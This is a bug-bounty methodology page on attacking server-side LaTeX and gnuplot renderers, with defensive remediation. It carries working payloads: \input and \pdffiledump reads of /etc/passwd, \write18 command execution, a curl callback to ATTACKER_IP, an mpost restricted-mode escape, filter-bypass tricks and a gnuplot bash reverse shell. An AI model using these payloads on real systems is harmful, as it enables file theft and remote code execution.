---
technology: "LaTeX / server-side TeX rendering"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
source: "corpus-grounded (command-context gate, internal coverage ledger) + upstream-verified: TeX Live web2c manual section 5.5 (shell_escape = p default since TeX Live 2009; --shell-escape / --no-shell-escape / --shell-restricted; shell_escape_commands whitelist; openin_any = a, openout_any = p), CVE-2016-10243 (mpost whitelisted -> arbitrary commands; MITRE/NVD, scumjr PoC 'Pwning coworkers thanks to LaTeX'), CVE-2023-32700 (LuaTeX < 1.17.0 shell-escape bypass via preserved io.popen; Debian DSA-5406/NVD), CVE-2024-43426 + CVE-2025-26525 (Moodle TeX-filter -> pdfTeX arbitrary file read, and the denylist patch-bypass via subscript rewrite; NVD + vicevirus write-up), ikotaslabs 2026-07-13 disclosure (14 memory-safety bugs in dvipdfmx/pdfTeX/dvips, no shell-escape required), Checkoway/Shacham/Rescorla USENIX LEET 2010 (TeX file-I/O primitives and previewer exfiltration), gnuplot reference manual (system / '!'), LaTeX listings package docs (\\lstinputlisting)"
provenance: "corpus-grounded: 4 contributing writeups (internal coverage ledger, gate documented in header); upstream CVEs verified against primary sources during enrichment; enrichment 2026-12-02 added where-the-money triage, VULNERABLE/SECURE deployment pairs, malicious-asset (no-shell-escape) crash/ACE path, noise/scope discipline, verified CVE table, coverage closeout and References — sources: TeX Live web2c manual, tug.org mailing lists, NVD/Debian/Red Hat trackers for CVE-2016-10243/2023-32700/2024-43426/2025-26525, ikotaslabs 2026 disclosure, gnuplot manual, Moodle MDL-82745; basis of this page summarized from the unit ledger"
last-refresh: 2026-12-02
---

Companion page: [[latex|LaTeX overview]] — what this surface is and where you will meet it. Tool notes live in the tools vault; Appendix A names tools in prose.

# Server-side LaTeX bug bounty methodology

**Scope:** web services and batch jobs that pass user-controlled text to a TeX engine (equation renderers, markdown/PDF pipelines, template compilers), plus their plotting siblings (gnuplot scripts consumed by scheduled jobs). **Out of scope:** client-side editors that render in the browser, and generic LFI in the wrapping application — the engine must be in the chain.

**Authorization:** these chains read files and potentially execute commands as the service user. Stay inside granted scope, prefer existence-probes (`/etc/hostname`) over dumping credential files, and treat execution demos as end-of-chain evidence only.

## Where the money is (triage priority)

Every "paste an equation / submit markdown / build my document" surface is a Turing-complete interpreter with file I/O enabled by default. Work this table top-down on a fresh target — the top two rows are available on almost every unhardened renderer; the rest depend on deployment choices.

| Priority | Class | Typical shape | Severity |
|---|---|---|---|
| 1 | **Arbitrary file read** (`openin_any = a` default) | `\input`, `\lstinputlisting`, `\pdffiledump`, `\openin`/`\read` loop — reads any path the compile user can open, even under `--no-shell-escape` | High–Critical (depends on file sensitivity) |
| 2 | **Unrestricted shell escape** (`-shell-escape` / `shell_escape = t`) | `\immediate\write18{cmd}`, `\input{\|cmd}` execute directly as the service user | Critical (RCE) |
| 3 | **Restricted-mode escape** (`shell_escape = p`) | a whitelisted helper that runs commands itself — `mpost -tex=bash` (CVE-2016-10243); LuaTeX `io.popen` recovery (CVE-2023-32700) | Critical (RCE) |
| 4 | **Filter bypass** (blocklist of control-sequence names) | alternate primitive / prefix / catcode / delimiter / subscript-rewrite (CVE-2025-26525) reaches a blocked capability | escalates 1–3 |
| 5 | **gnuplot `.plt` cron sibling** | `system "cmd"` in a writable, scheduler-watched directory — frequently runs as root | Critical (root RCE) |
| 6 | **File write into a served/watched tree** (`openout_any = p`, but not inside the compile dir) | `\openout`/`\write` drops a file a web server or cron then executes | High–Critical (chains to RCE) |
| 7 | **Malicious-asset crash / ACE** (no shell escape needed) | crafted image / font / font-map triggers memory-safety bugs in dvips / dvipdfmx / pdfTeX (2026 disclosure) | Medium (DoS) – Critical (ACE on unhardened binaries) |
| 8 | **Info disclosure via error/log oracle** | `\message`/`\errmessage`/log text returned to the client leaks paths, versions, file contents | Low–Medium (amplifier) |

Phase 1 maps the filter; Phase 2 banks the read (almost always present); Phases 3–3b are the execution payouts; Phase 4 is bypass; Phases 4b–4c are the sibling and asset paths; Phase 5 is post-exploitation.

## Decision tree (one screen)

1. Rendered output contains your literal input → Phase 1 (map the filter with control sequences of every family).
2. A control sequence compiles → Phase 2 (file read; escalate typeset read to verbatim read).
3. Read confirmed → Phase 3 (shell-escape triage: none / restricted / full).
4. Restricted mode → Phase 3b (whitelist escapes) before giving up on execution.
5. Read-only and hardened → Phase 4 (loot paths that matter; then check the gnuplot/cron sibling and the malicious-asset path).
6. Execution confirmed → Phase 5 (stabilize and loot the compile user's context).

## Phase 1 — Fingerprint the renderer and its filter

**Precondition:** a surface that returns an artifact (PNG/PDF) or error text derived from your input. If your text comes back untouched as HTML, the engine is not in the chain — out of scope.

- Enumerate the surface: the render endpoint's parameters, whether output is PNG/PDF/error text, whether the web root directory-lists (boilerplate `.tex` files and package lists are commonly exposed next to the renderer script).
- Read the boilerplate if you can: `\usepackage{...}` lines are the capability list (`listings` → verbatim input; `gnuplottex`/`epstopdf`-adjacent packages → helper-binary execution; `pandoc`-generated boilerplate → raw-attribute blocks may pass).
- Map the filter with one probe per family and record the exact rejection:
  `\input{/etc/hostname}` (classic read) · `\lstinputlisting{/etc/hostname}` (package read) · `\pdffiledump{0}{64}{/etc/hostname}` (pdfTeX dump primitive) · `\immediate\write18{id}` (shell) · `\input{|id}` (pipe shell) · `\openin5=/etc/hostname` (below-typesetting read).
- Note mode restrictions: "inline math only / one-liner" is not a boundary — control sequences execute inside `$...$`.

**Fingerprint the engine** — it dictates which escapes are live. The engine name usually appears in returned error text or the PDF producer string:

```bash
# if a PDF comes back, the producer string names the engine + version
curl -s "https://render.example.com/eq?src=\$x\$" -o out.pdf
strings out.pdf | grep -iE 'pdfTeX|LuaTeX|XeTeX|Producer'
# -> "pdfTeX-1.40.26" / "This is LuaHBTeX, Version 1.18.0" etc.
```

- **pdfTeX** → `\pdffiledump`/`\pdffilesize`/`\pdfmdfivesum` primitives are available (clean reads, Phase 2).
- **LuaTeX** → Lua layer; historically the `io.popen` recovery bypass (CVE-2023-32700) ran commands even with shell escape off — fingerprint the version.
- **XeTeX** → no `\pdf*` primitives; falls back to `\input`/`\openin`.

**Evidence to capture:** the raw rejection string for each probed family (filter message vs. "could not compile" vs. silent drop are distinguishable oracles), the engine + version, and the package list. This is your Phase-2/3 routing map; record it verbatim before sending a second payload.

## Phase 2 — File read (the default-allowed family)

**Precondition:** any control-sequence family from Phase 1 compiled. Reading is the default posture: `openin_any = a` lets the engine open **any path the compile user can read**, and this holds even under `--no-shell-escape`. The read is nearly always the reliable finding; the work is clean extraction.

Escalate from noisy to clean extraction:

```latex
% 1. typeset read (mangled: catcodes, fonts, line breaks; commonly blocklisted)
\input{/etc/passwd}

% 2. verbatim-ish read via the listings package (rarely blocklisted)
\lstinputlisting{/etc/passwd}
$\lstinputlisting{/etc/passwd}$          % wrapped for inline-math-only services

% 3. pdfTeX dump primitive — hex of an arbitrary byte window (pdfTeX only)
\message{[[\pdffiledump offset 0 length 256 {/etc/passwd}]]}

% 4. clean read below the typesetting layer (Checkoway et al. exfiltration loop)
\newread\foo \openin\foo=/etc/passwd
\loop\unless\ifeof\foo \read\foo to \line
  \message{^^J<<<\meaning\line>>>^^J}   % marker-tagged, unexpanded
\repeat \closein\foo
```

- The `\message` output lands in the log/error text the service returns; `\meaning` prints the line without executing it, so hostile file contents do not explode in the engine.
- `\pdffiledump` is what the Moodle TeX-filter advisories (CVE-2024-43426, then the patch-bypass CVE-2025-26525) weaponized — a single primitive that hex-dumps a chosen byte range, surviving image-only output because you can relay the hex through the error channel.
- If output is an image only, read in small windows and prefer files whose content survives rendering (hash files, configs). `\pdffilesize{/path}` and `\pdfmdfivesum file{/path}` confirm existence and integrity without rendering content — use them to triage targets before a noisy full read.
- Standard targets in order of value: web server vhost configs (`/etc/apache2/sites-enabled/*`, nginx includes) → `.htaccess` → sibling `.htpasswd` (crack `$apr1$` offline — John the Ripper with a rockyou-sized list) → application source next to the renderer → `/proc/self/environ` and `/proc/self/cgroup` (reveals the service's container/unit name and injected secrets) → the systemd unit file → the real webroot and its source, then environment files and SSH keys of the compile user.

**Decision point:** read confirmed under `--no-shell-escape` → the finding is the file read; go to Phase 3 only to establish the shell-escape posture (and Phase 4c for the asset path). Read blocked but some other family compiled → Phase 4 (bypass).

**Evidence to capture:** one existence-probe (`\pdffilesize` of `/etc/hostname`) plus one small, non-sensitive read (e.g. the first line of `/etc/hostname`) as proof. Do not dump credential files wholesale — a single cross-boundary read is the standard proof; name the sensitive files you *could* have read rather than exfiltrating them.

## Phase 3 — Shell-escape triage

**Precondition:** a read is confirmed (so you know control sequences execute). Now determine the execution posture — the single fact your report turns on.

```latex
\immediate\write18{id > /tmp/pwn.out}   % full escape: executes at once
\input{|"id > /tmp/pwn.out"}            % pipe form, same gate
\write18{...}                           % without \immediate runs at page shipout
```

The three postures and how to tell them apart:

- **Nothing executes** (`--no-shell-escape` / `shell_escape = f`): no helper runs, the log shows no `\write18` activity. Stop testing execution; the finding is the file read (and the sibling-job angle, Phase 4b; the asset angle, Phase 4c).
- **Executes** (`-shell-escape` / `shell_escape = t`): either the deployment passes `-shell-escape` (some package "needed" it) or the config set `t`. Confirm blind with an out-of-band callback since stdout rarely returns:

  ```latex
  \immediate\write18{curl http://ATTACKER_IP/$(id -u -n)}   % DNS/HTTP callback carries the result
  ```

  Document *why* it executed — the flag's presence is the report's core fact.
- **Errors mention an unapproved command name** ("restricted \write18 ... command not allowed"): you are in **restricted mode** (`shell_escape = p`, the TeX Live default since 2009) — go to Phase 3b.

**Decision point:** full escape → you have RCE; one callback is the proof, then Phase 5. Restricted → Phase 3b. Off → bank the read, pivot to 4b/4c.

**Evidence to capture:** the exact log line distinguishing the posture, and (for full escape) a single out-of-band callback hit with a unique token — never a reverse shell as the opening proof. Gate any state-changing command (file write, network beyond the callback) explicitly in the report as "demonstrated once, not automated".

### 3b. Restricted-mode escapes (whitelisted helpers)

The whitelist (`shell_escape_commands`: bibtex, bibtex8, extractbb, kpsewhich, makeindex, repstopdf, mpost and friends, per engine/version) contains members that run commands themselves:

```latex
% CVE-2016-10243 — mpost whitelisted -> arbitrary command execution
\immediate\write18{mpost -ini "-tex=bash -c '(id;uname -sm)>/tmp/pwn'" "x.mp"}
% then read /tmp/pwn back with the Phase 2 loop
```

- Probe each whitelist member's argument surface before concluding restricted mode is safe; the epstopdf/repstopdf family (ghostscript wrappers) has its own hardening history, and `-tex=`/`--tex=` style options on MetaPost tools are the classic argument-injection escape.
- **LuaTeX is its own case.** CVE-2023-32700 (LuaTeX < 1.17.0, shipped through TeX Live 2017–2023 and MiKTeX < 23.5) left the original `io.popen` reachable via `debug.getupvalue` even with shell escape disabled — a document could run arbitrary shell commands with no `-shell-escape` at all. Fingerprint the LuaTeX version (Phase 1); anything below 1.17.0 is an execution finding regardless of the posture you measured in Phase 3.
- **Escalation via write primitives:** `\write`/`\openout` to a webroot or cron-watched directory is clamped by `openout_any = p` but NOT inside the compile tree — a renderer writing output into a served directory can be steered to drop files (triage-table row 6). Chain a dropped `.php`/`.plt`/CGI into execution by whatever picks the directory up.

**Evidence to capture:** name the whitelisted helper you abused and the argument that turned it into a command runner; a single callback through that helper is the proof. If restricted mode genuinely holds (every whitelist member rejects argument injection and the engine is a patched LuaTeX/pdfTeX), say so explicitly — "restricted = done" is a claim you must have tried to disprove (see coverage closeout).

## Phase 4 — Filter bypass patterns (when Phase 1 probes bounced)

The design's characteristic mistake is **filtering control-sequence names at the web layer** while the engine offers hundreds of equivalent primitives. A blocklist is defeated by a primitive from a different blog post:

- **Different primitive, same capability:** blocklisted `\input` → `\lstinputlisting`, `\InputIfFileExists`, `\verbatiminput` (package-dependent), `\pdffiledump`, or the `\openin` loop.
- **Prefix shift:** blocklist matches `\write18{` → `\immediate\write18{`; commands without `\immediate` queue until shipout (later, but still executes).
- **Construction / catcode:** `\csname write18\endcsname`-style indirection and `\catcode` reassignment hide names from string filters; `\expandafter` and `\string` rebuild a blocked name from pieces.
- **Delimiter requirement:** payloads rejected bare but accepted inside `$...$` (or `\(...\)`) — the wrapper is part of the payload.
- **Layer confusion:** in pandoc pipelines, the markdown layer looks safe but a raw block (`` `...`{=latex} `` with raw_attribute enabled) reopens the engine verbatim.
- **Rewrite-residue (CVE-2025-26525):** a filter that *rewrites* a banned token instead of rejecting the request can leave a live control sequence behind. Moodle's denylist rewrote `\pdffiledump` to `forbiddenkeyword_\pdffiledump`; because TeX reads `_` as the subscript operator, `\pdffiledump` remained a valid, executing control sequence. Any "sanitizer" that prepends/wraps rather than deletes-and-fails is suspect — probe it by submitting a banned name and checking whether the engine still acted on it.

**VULNERABLE vs SECURE — the web-layer filter itself** (the root cause of rows 1–4):

```php
// VULNERABLE — denylist of control-sequence names, applied by rewriting.
// Misses alternate primitives, prefixes, catcode tricks; and the rewrite
// leaves a live \pdffiledump behind (CVE-2024-43426 -> CVE-2025-26525).
$deny = ['\\input','\\write','\\read','\\pdffiledump','catcode','^^'];
foreach ($deny as $kw)
    $formula = preg_replace('/'.preg_quote($kw,'/').'/i', 'forbidden_'.$kw, $formula);
run_pdflatex($formula);
```

```bash
# SECURE — do not parse TeX for safety; constrain the engine and the host.
# No blocklist can enumerate an interpreter's primitives.
pdflatex -no-shell-escape -interaction=nonstopmode "$job"      # shell escape OFF
#   + run in a throwaway sandbox with no network and a read-only root:
#     - dedicated unprivileged uid, cgroup CPU/mem/time limits, no outbound net
#     - bind-mount only the job dir; set openin_any=p + openout_any=p in texmf.cnf
#     - a fresh container/microVM per compile, destroyed after
TEXMFVAR=/tmp/job env openin_any=p openout_any=p \
  firejail --net=none --private=/srv/job pdflatex -no-shell-escape "$job"
```

The secure posture is a property of the *deployment*, not the input: no filter is the control, the sandbox is. When you report a bypass, point the remediation at "sandbox + `-no-shell-escape` + `openin_any=p`", not at "add my bypass to the blocklist".

**Evidence to capture:** the blocked probe, the equivalent bypass that compiled, and the capability you reached through it (read or execute). One working bypass per capability is enough — do not enumerate every primitive against the live target.

## Phase 4b — The gnuplot .plt sibling

Adjacent plotting jobs are a separate, root-flavored path:

- Enumerate scheduled interpreters: cron units or scripts that walk a directory and run `gnuplot <file>` on every `.plt` (or `.gp`) found — often as root, often on stats-rendering hosts.
- The directory is frequently world-writable while unreadable (`drwxrwxr-x` vs listing denied): write a probe script, do not try to read the directory.

```gnuplot
# probe: system runs the string through the OS default shell in a subprocess
system "id > /tmp/pwn.out"
# capture stdout into a gnuplot variable (then write it where you can read it)
out = system("id")
# bind-shell variant (authorized engagements only, gated as end-of-chain proof)
system "bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/1337 0>&1'"
```

- `!` is the interactive shorthand for `system`; in scripts the function form is reliable. The subprocess exit status lands in `GPVAL_SYSTEM_ERRNO`/`GPVAL_SYSTEM_ERRMSG`, and on Unix the shell used is `$SHELL` — useful when the default shell is non-POSIX.
- gnuplot's `system` is **not** gated by any TeX `shell_escape` setting — it is an unconditional execution primitive the moment your `.plt` is interpreted. Success is execution on the next scheduler tick, at the scheduler's privilege (frequently root).

**Evidence to capture:** a single `system "id > <readable-path>"` whose output you then retrieve, plus the `id` showing the executing user — engine user vs root changes the whole report. Do not drop a persistent reverse shell in a shared directory; demonstrate once and clean up the probe file.

## Phase 4c — Malicious-asset crash / ACE (no shell escape required)

A distinct path that does **not** depend on `\write18`, the whitelist, or `openin_any`: the engine's own *parsers* for embedded images, PDF streams, fonts, and font maps have memory-safety bugs reachable simply by compiling a document that references a crafted asset. The 2026 TeX Live disclosure catalogued 14 such bugs — **dvipdfmx** (7: stack/heap buffer overflow and integer overflow in embedded-image, PDF-stream and font parsing), **pdfTeX** (5: heap out-of-bounds read/write in TrueType font parsing), **dvips** (2: stack overflow in font-map/font parsing). Several reach arbitrary code execution, and the distinction between "crash" and "ACE" is binary hardening: the disclosure notes that official tug.org binaries shipped without PIE, stack protection or bounds checking, so bugs that are mere crashes on distro-rebuilt TeX Live escalate to ACE on the upstream binaries.

```latex
% the trigger is an \includegraphics / font reference, not a shell primitive
\documentclass{article}\usepackage{graphicx}
\begin{document}\includegraphics{crafted.png}\end{document}   % malformed image -> parser bug
```

- **When to reach for it:** the engine is hardened (`--no-shell-escape`, patched LuaTeX, restricted mode holding) *and* the service lets you supply or reference an image/font (upload, URL fetch, or a `\includegraphics` that resolves within the job dir). This is the path when execution otherwise looks closed.
- **Discipline:** a parser-memory bug is, by nature, a potential crash of the shared render worker. Send **one** crafted asset and observe — a crash is a DoS finding; do not loop it, and do not fuzz the live worker. Treat ACE as end-of-chain and only against a target whose rules of engagement explicitly permit memory-corruption testing.
- **Version gate:** confirm the TeX Live build/version (Phase 1) and whether it is an upstream tug.org binary or a distro rebuild before claiming ACE rather than DoS — the hardening difference is the whole severity argument.

**Evidence to capture:** the single asset sent, the observed effect (worker 5xx / timeout / restart for a crash; a controlled callback only if ACE is in scope and demonstrated once), and the exact engine version string.

## Phase 5 — Post-execution

- Identify the executing user (`id`) — engine user vs root (cron sibling) changes the report entirely.
- Loot order for the compile user: environment/config of the render service (`/proc/self/environ`), credentials in the webroot, the filter's own blocklist file (it documents what the operators feared), and any sibling services' configs revealed by the vhost files you read.
- Persist only within scope; the standard proof is a callback plus one file read across privilege boundaries.

## Noise and scope discipline (what NOT to do at volume)

The engine-side payloads are single-request by nature — keep them that way.

- **One probe per filter family**, not a fuzzing run. The Phase-1 table is five requests; record the oracle differences instead of brute-forcing primitives.
- **Never loop the memory-safety path (4c).** A crafted asset can crash or corrupt the shared render worker; repeated sends are a self-inflicted DoS on a production service and are rarely in scope. One send, observe, stop.
- **Reads are existence-probes first.** `\pdffilesize`/`\pdfmdfivesum` before a full dump; read small windows; never exfiltrate credential files in bulk when naming them proves impact.
- **No persistent artifacts in shared directories.** The gnuplot `.plt` directory and any `openout`-writable tree are shared with the service; drop one probe file, retrieve it, delete it. Do not leave reverse shells or web shells behind as "proof".
- **Callbacks use unique tokens**, so a triager can correlate your single request to your single hit — not a flood against your collaborator.
- **State-changing demos are gated and one-shot.** Command execution, file writes outside the job dir, and network egress beyond a tagged callback are demonstrated exactly once and documented as such.

## Verified CVE quick table

Current-year advisories that define a live technique sit at the top; older entries are one-line context for the escape classes they anchor.

| Component | CVE | Technique it anchors | Fixed / status |
|---|---|---|---|
| Moodle TeX filter → pdfTeX | CVE-2025-26525 | Denylist **patch-bypass**: rewriting `\pdffiledump` to `forbiddenkeyword_\pdffiledump` left the control sequence live (TeX reads `_` as subscript) — the model for "sanitizers that rewrite instead of reject" | Moodle 4.5.2 / 4.4.6 / 4.3.10 / 4.1.16 (2025-02) |
| Moodle TeX filter → pdfTeX | CVE-2024-43426 | Insufficient sanitization in the TeX notation filter → pdfTeX **arbitrary file read** (`\pdffiledump`); CVSS 7.5 — the file-read-through-equation-renderer archetype | Moodle 4.1.12 + branch fixes (2024-11) |
| dvipdfmx / pdfTeX / dvips | ikotaslabs 2026 disclosure (14 memory-safety bugs; CVE IDs withheld pending fixes) | **Malicious-asset crash / ACE with no shell escape** — crafted image/font/font-map; ACE on unhardened official binaries (Phase 4c) | disclosed 2026-07; patches rolling, verify build |
| LuaTeX < 1.17.0 | CVE-2023-32700 | Shell-escape **bypass with shell escape disabled** — original `io.popen` recovered via `debug.getupvalue`; one line: fingerprint LuaTeX version | LuaTeX 1.17.0 / TeX Live 2023 r66984 / MiKTeX 23.5 |
| TeX Live (mpost) | CVE-2016-10243 | **Restricted-mode escape** — whitelisted `mpost -tex=bash` runs arbitrary commands; one line: the archetype for Phase 3b | fixed; still the template for whitelist-member argument injection |

One line of context per older entry is deliberate — the methods (Phases 1–5) are the product, not the CVE archaeology. The 2024–2026 rows above are where the *live* techniques are: the Moodle pair for filter/rewrite bypass of a file read, and the 2026 disclosure for the no-shell-escape asset path.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked and could not break is evidence; a ticked checkbox is not. Record the method, the payload, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The engine reads an arbitrary file for an unauthenticated/low-priv caller | every read family (`\input`, `\lstinputlisting`, `\pdffiledump`, `\openin` loop, and bypasses from Phase 4) is blocked or the engine cannot open paths outside the job dir (`openin_any=p`) |
| Shell escape is reachable | `\write18` and the pipe form are inert, every `shell_escape_commands` member rejects argument injection, and the LuaTeX build is ≥ 1.17.0 (CVE-2023-32700 closed) |
| A blocklist bypass reaches a blocked capability | no alternate primitive / prefix / catcode / delimiter / rewrite-residue path reaches read or execute |
| A sibling scheduler executes attacker input | no cron/batch job interprets a writable `.plt`/`.gp`/`.tex` tree, or the directory is not writable by your context |
| A write primitive lands in a served/executed tree | `openout_any=p` holds and no reachable output directory is picked up by a web server or scheduler |
| A crafted asset crashes or executes in the render worker | the TeX Live build carries the 2026 parser fixes (verify version), or the asset path is unreachable (no upload / no `\includegraphics` resolution) |

The claim you can rarely close from outside: whether the compile runs in a real sandbox (fresh container/microVM, no network, dropped privileges). Name sandboxing as a deployment requirement on the operator, not a property you verified, unless an execution demo proved the blast radius.

## Command quick reference

```latex
$\lstinputlisting{/etc/passwd}$                              % verbatim read (listings)
\message{[[\pdffiledump offset 0 length 256 {/etc/passwd}]]} % pdfTeX dump read
\pdffilesize{/etc/hostname}                                  % existence probe (no render)
\newread\f \openin\f=X \read\f to\l \message{\meaning\l}     % clean read loop
\immediate\write18{cmd}                                      % shell (full escape)
\input{|"cmd"}                                               % pipe-input shell
\immediate\write18{mpost -ini "-tex=bash -c 'cmd'" "x.mp"}   % restricted-mode escape
\csname write18\endcsname{cmd}                               % catcode/csname name hiding
```

```gnuplot
system "id > /tmp/pwn.out"      % gnuplot execution (ungated by TeX shell_escape)
out = system("id")             % capture stdout into a variable
```

## Appendix A — Tools in prose

Port scans and service fingerprinting with nmap; hash cracking of `$apr1$`/bcrypt web credentials with John the Ripper or hashcat; HTTP probing and parameter tampering with curl or Burp Suite; out-of-band callbacks via a listener with nc/ncat or an interact.sh-style collaborator; PDF producer-string and `strings` inspection to fingerprint the engine; signature/HMAC recomputation in CyberChef when the pipeline forwards to signed integrations. The engine-side payloads themselves need only the renderer's own form.

## References

- TeX Live web2c manual §5.5, restricted shell escape and `shell_escape` / `shell_escape_commands` / `openin_any` / `openout_any` — https://www.tug.org/texinfohtml/web2c.html
- tex-live list, security of restricted shell escape (2009) — https://tug.org/pipermail/tex-live/2009-July/021574.html
- tex-live list, `shell_escape_commands` contents — https://tug.org/pipermail/tex-live/2009-April/020717.html
- NVD, CVE-2016-10243 (mpost restricted-mode arbitrary command execution) — https://nvd.nist.gov/vuln/detail/CVE-2016-10243
- NVD, CVE-2023-32700 (LuaTeX shell-escape bypass via preserved io.popen) — https://nvd.nist.gov/vuln/detail/CVE-2023-32700
- Debian DSA-5406-1, texlive-bin (CVE-2023-32700) — https://www.debian.org/security/dsa-5406
- NVD, CVE-2024-43426 (Moodle TeX filter → pdfTeX arbitrary file read) — https://nvd.nist.gov/vuln/detail/CVE-2024-43426
- NVD, CVE-2025-26525 (Moodle TeX filter denylist patch-bypass) — https://nvd.nist.gov/vuln/detail/CVE-2025-26525
- vicevirus, "TeX-ing the Limits: When a Patch Falls Short (CVE-2025-26525)" — https://vicevirus.github.io/posts/cve-2025-26525/
- ikotaslabs, "Discovery and Disclosure of 14 Vulnerabilities in TeX Live" (2026-07-13) — https://ikotaslabs.com/en/news/2026-07-13
- gnuplot reference manual, `system` / `!` / `GPVAL_SYSTEM_*` — https://www.chiark.greenend.org.uk/doc/gnuplot/htmldocs/node509.html
- Checkoway, Shacham, Rescorla, "Are Text-Only Data Formats Safe? Or, Use This LaTeX Class File to Pwn Your Computer" (USENIX LEET 2010) — https://www.usenix.org/legacy/event/leet10/tech/full_papers/Checkoway.pdf
- LaTeX listings package documentation (`\lstinputlisting`) — https://ctan.org/pkg/listings
- scumjr, "Pwning coworkers thanks to LaTeX" (CVE-2016-10243 PoC) — https://scumjr.github.io/2016/11/28/pwning-coworkers-thanks-to-latex/
